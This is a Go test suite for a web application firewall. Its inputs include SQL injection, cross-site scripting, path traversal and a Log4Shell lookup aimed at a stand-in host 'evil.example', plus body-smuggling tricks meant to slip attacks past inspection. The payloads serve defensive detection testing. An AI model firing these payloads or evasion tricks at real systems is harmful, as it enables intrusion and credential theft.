package waf

import (
	"io"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"strings"
	"testing"
)

var client = netip.MustParseAddr("203.0.113.5")

func filter(t *testing.T, block bool, ex ...int) *Filter {
	t.Helper()
	f, err := NewCache().Get(Options{Block: block, Paranoia: 1, Threshold: 5, Exclusions: ex})
	if err != nil {
		t.Fatal(err)
	}
	return f
}

func TestAttacksAreBlocked(t *testing.T) {
	f := filter(t, true)
	for name, target := range map[string]string{
		"sql injection":  "/?id=" + url.QueryEscape("1' OR '1'='1' UNION SELECT password FROM users--"),
		"script":         "/?q=" + url.QueryEscape("<script>alert(document.cookie)</script>"),
		"file traversal": "/?file=" + url.QueryEscape("../../../../etc/passwd"),
		"log4shell":      "/?x=" + url.QueryEscape("${jndi:ldap://evil.example/a}"),
	} {
		r := httptest.NewRequest("GET", "http://app.example.com"+target, nil)
		r.Header.Set("User-Agent", "Mozilla/5.0")
		r.Header.Set("Accept", "*/*")
		res, err := f.Inspect(r, client, 1234)
		if err != nil {
			t.Fatal(err)
		}
		if !res.Blocked || len(res.Matches) == 0 {
			t.Errorf("%s: %+v", name, res)
		}
	}
}

func TestDetectOnlyReportsButDoesNotBlock(t *testing.T) {
	r := httptest.NewRequest("GET", "http://a.example.com/?q="+url.QueryEscape("<script>alert(1)</script>"), nil)
	r.Header.Set("User-Agent", "Mozilla/5.0")
	res, err := filter(t, false).Inspect(r, client, 1)
	if err != nil || res.Blocked || !res.Hit || len(res.Matches) == 0 {
		t.Fatalf("%+v %v", res, err)
	}
}

func TestOrdinaryRequestsPassAndBodySurvives(t *testing.T) {
	f := filter(t, true)
	big := strings.Repeat("a", BodyLimit*3)
	for name, c := range map[string]struct{ ct, body string }{
		"json login":        {"application/json", `{"Username":"sam","Pw":"correct horse battery"}`},
		"large upload":      {"application/octet-stream", big},
		"file upload":       {"multipart/form-data; boundary=XX", "--XX\r\nContent-Disposition: form-data; name=\"photo\"; filename=\"beach.jpg\"\r\nContent-Type: image/jpeg\r\n\r\n" + strings.Repeat("x", 5000) + "\r\n--XX--\r\n"},
		"large file upload": {"multipart/form-data; boundary=XX", "--XX\r\nContent-Disposition: form-data; name=\"photo\"; filename=\"beach.jpg\"\r\nContent-Type: image/jpeg\r\n\r\n" + big + "\r\n--XX--\r\n"},
		"form":              {"application/x-www-form-urlencoded", "name=Sam&city=Sydney"},
	} {
		r := httptest.NewRequest("POST", "http://jellyfin.example.com/Users/AuthenticateByName", strings.NewReader(c.body))
		r.Header.Set("User-Agent", "Mozilla/5.0")
		r.Header.Set("Content-Type", c.ct)
		r.Header.Set("Accept", "*/*")
		res, err := f.Inspect(r, client, 1)
		if err != nil || res.Hit {
			t.Errorf("%s: %+v %v", name, res, err)
		}
		got, _ := io.ReadAll(r.Body)
		if string(got) != c.body {
			t.Errorf("%s: body changed: %d bytes, want %d", name, len(got), len(c.body))
		}
	}
}

func TestMethodsAppsRelyOn(t *testing.T) {
	f := filter(t, true)
	for _, m := range []string{"GET", "HEAD", "POST", "PUT", "PATCH", "DELETE", "OPTIONS", "PROPFIND", "MKCOL", "MOVE", "REPORT"} {
		r := httptest.NewRequest(m, "http://cloud.example.com/remote.php/dav/files/sam", nil)
		r.Header.Set("User-Agent", "Mozilla/5.0")
		if res, err := f.Inspect(r, client, 1); err != nil || res.Hit {
			t.Errorf("%s: %+v %v", m, res, err)
		}
	}
}

func TestBodyAttackAndExclusion(t *testing.T) {
	send := func(f *Filter) Result {
		r := httptest.NewRequest("POST", "http://a.example.com/", strings.NewReader(`{"q":"1' UNION SELECT password FROM users--"}`))
		r.Header.Set("User-Agent", "Mozilla/5.0")
		r.Header.Set("Content-Type", "application/json")
		res, err := f.Inspect(r, client, 1)
		if err != nil {
			t.Fatal(err)
		}
		return res
	}
	res := send(filter(t, true))
	if !res.Blocked {
		t.Fatalf("not blocked: %+v", res)
	}
	var ids []int
	for _, m := range res.Matches {
		ids = append(ids, m.ID)
	}
	if res := send(filter(t, true, ids...)); res.Hit {
		t.Errorf("still hit after excluding %v: %+v", ids, res)
	}
}

func BenchmarkOrdinaryRequest(b *testing.B) {
	f, err := NewCache().Get(Options{Block: true, Paranoia: 1, Threshold: 5})
	if err != nil {
		b.Fatal(err)
	}
	for b.Loop() {
		r := httptest.NewRequest("GET", "http://jellyfin.example.com/Items?ParentId=abc123&Limit=50&SortBy=DateCreated", nil)
		r.Header.Set("User-Agent", "Mozilla/5.0")
		if _, err := f.Inspect(r, client, 1); err != nil {
			b.Fatal(err)
		}
	}
}

func TestBodiesThatHideAnAttack(t *testing.T) {
	const attack = "1' UNION SELECT password FROM users--"
	js := `{"q":"` + attack + `"}`
	part := "--XX\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n" + attack + "\r\n--XX--\r\n"
	block, detect := filter(t, true), filter(t, false)
	allowLarge := filter(t, true, RuleTooLarge)
	send := func(f *Filter, ct, body string) Result {
		t.Helper()
		r := httptest.NewRequest("POST", "http://a.example.com/", strings.NewReader(body))
		r.Header.Set("User-Agent", "Mozilla/5.0")
		r.Header.Set("Accept", "*/*")
		if ct != "" {
			r.Header.Set("Content-Type", ct)
		}
		res, err := f.Inspect(r, client, 1)
		if err != nil {
			t.Fatal(err)
		}
		if got, _ := io.ReadAll(r.Body); string(got) != body {
			t.Errorf("body changed: %d bytes, want %d", len(got), len(body))
		}
		return res
	}
	large := `{"p":"` + strings.Repeat("a", BodyLimit) + `","q":"` + attack + `"}`
	for name, c := range map[string]struct{ ct, body string }{
		"byte order mark": {"application/json", "\xef\xbb\xbf" + js},
		"two boundaries":  {"multipart/form-data; boundary=XX; boundary=YY", part},
		"padding":         {"application/json", large},
		"many values":     {"application/x-www-form-urlencoded", strings.Repeat("a&", 4100) + "q=" + attack},
	} {
		if res := send(block, c.ct, c.body); !res.Blocked || len(res.Matches) == 0 {
			t.Errorf("%s: %+v", name, res)
		}
	}
	if res := send(detect, "application/json", "\xef\xbb\xbf"+js); !res.Hit || res.Blocked {
		t.Errorf("log only: %+v", res)
	}
	if res := send(allowLarge, "application/json", large); res.Hit {
		t.Errorf("rule ignored, but: %+v", res)
	}
}
